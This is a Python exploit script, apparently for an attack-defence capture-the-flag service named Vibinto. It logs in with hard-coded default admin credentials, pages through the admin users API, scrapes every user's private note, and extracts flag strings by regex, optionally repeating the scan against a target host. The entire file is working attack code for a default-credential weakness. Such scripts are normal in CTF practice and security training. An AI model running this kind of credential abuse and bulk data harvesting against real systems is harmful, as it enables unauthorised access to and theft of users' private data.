#!/usr/bin/env python3
"""Vibinto admin exploit: use the default admin account and read every note.

Default training credentials: `atl$$$` / `iloveyou`.
The admin API lists users and returns `note` from /api/admin/users/{id}; this is
place 1 (the secret bio is not included in admin responses).

Examples:
  VIBINTO_PORT=8080 python3 sploits/admin.py HOST
  VIBINTO_PORT=8080 python3 sploits/admin.py HOST --password iloveyou
  VIBINTO_PORT=8080 python3 sploits/admin.py HOST --watch --delay 10
"""

import json
import os
import re
import sys
import time

import requests

HOST = "127.0.0.1"
PORT = int(os.environ.get("VIBINTO_PORT", "8080"))
BASE = f"http://{HOST}:{PORT}"
FLAG_PATTERN = r"[a-zA-Z]{31}="
TIMEOUT = 5


def login_admin(session, login, password):
    response = session.post(
        f"{BASE}/api/login",
        json={"login": login, "password": password},
        timeout=TIMEOUT,
    )
    if response.status_code != 200:
        raise RuntimeError(f"admin login failed: HTTP {response.status_code}")
    response = session.get(f"{BASE}/api/me", timeout=TIMEOUT)
    if response.status_code != 200 or not response.json().get("is_admin"):
        raise RuntimeError("default credentials do not have administrator access")


def all_profiles(session):
    profiles = []
    after = 0
    for _ in range(1000):
        response = session.get(
            f"{BASE}/api/admin/users?after={after}",
            timeout=TIMEOUT,
        )
        if response.status_code != 200:
            raise RuntimeError(f"admin users failed: HTTP {response.status_code}")
        users = response.json().get("users", [])
        for user in users:
            if user.get("display_name") is None:
                continue
            response = session.get(
                f"{BASE}/api/admin/users/{user['id']}",
                timeout=TIMEOUT,
            )
            if response.status_code == 200:
                profiles.append(response.json())
        if len(users) < 100:
            break
        after = users[-1]["id"]
    return profiles


def flags_once(session):
    flags = []
    for profile in all_profiles(session):
        # Admin API exposes note (place 1), but not secret_bio (place 2).
        flags.extend(re.findall(FLAG_PATTERN, profile.get("note") or ""))
    return flags


def main():
    global HOST, BASE
    import argparse

    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("host", nargs="?", default=HOST)
    parser.add_argument("--login", default=os.environ.get("VIBINTO_ADMIN_LOGIN", "atl$$$"))
    parser.add_argument("--password", default=os.environ.get("VIBINTO_ADMIN_PASSWORD", "iloveyou"))
    parser.add_argument("--watch", action="store_true", help="repeat scans")
    parser.add_argument("--delay", type=float, default=10.0, help="delay between scans")
    args = parser.parse_args()

    HOST, BASE = args.host, f"http://{args.host}:{PORT}"

    session = requests.Session()
    login_admin(session, args.login, args.password)
    seen = set()
    while True:
        for flag in flags_once(session):
            if flag not in seen:
                seen.add(flag)
                print(flag, flush=True)
        if not args.watch:
            break
        time.sleep(args.delay)


if __name__ == "__main__":
    try:
        main()
    except Exception as error:
        print(f"admin exploit failed: {error}", file=sys.stderr)
        sys.exit(1)
